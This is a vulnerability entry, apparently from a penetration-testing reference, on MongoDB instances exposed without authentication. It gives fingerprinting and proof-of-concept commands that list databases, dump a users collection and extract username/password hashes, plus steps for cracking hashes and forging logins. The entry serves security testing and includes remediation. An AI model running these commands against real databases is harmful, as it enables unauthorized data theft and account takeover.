---
title: MongoDB Unauthorized Access (Direct Database Dump)
cve: None (configuration flaw)
severity: critical
cvss: 9.0
product: MongoDB
versions: Any (auth not enabled)
ports: 27017
keywords: mongodb, unauthorized, database dump, database, nosql
entry: mongod without auth, exposed externally
verified: false
sources: Compiled from public sources (configuration flaw category)
---

## Fingerprinting

```
nc -vz target 27017
mongosh "mongodb://target:27017" --eval 'db.adminCommand({listDatabases:1})'
```

## Prerequisites

- mongod running without `--auth` and listening on 0.0.0.0.

## PoC

```bash
# 1) List databases
mongosh "mongodb://target:27017" --quiet --eval 'db.adminCommand({listDatabases:1}).databases.map(d=>d.name)'

# 2) Dump a collection (only 5 records as proof)
mongodump "mongodb://target:27017/app" --collection=users --out=/tmp/mg --limit=5
ls -la /tmp/mg/app/users.bson

# 3) Find admin credentials
mongosh "mongodb://target:27017/app" --quiet --eval 'db.users.find({},{username:1,password:1}).limit(3).toArray()'
# Verdict: obtaining username/password hashes = hit
```

## Exploitation Steps

1. First listDatabases (read-only);
2. Pick a business database (app/member/admin), grab 5 records;
3. Convert hashes to hashcat format; session tables allow direct login forgery;
4. Evidence: database name + collection name + one record (redacted).

## Remediation and Mitigation

- Enable auth + strong passwords; listen on internal network only; disable `$where`.

## References

- MongoDB security checklist.
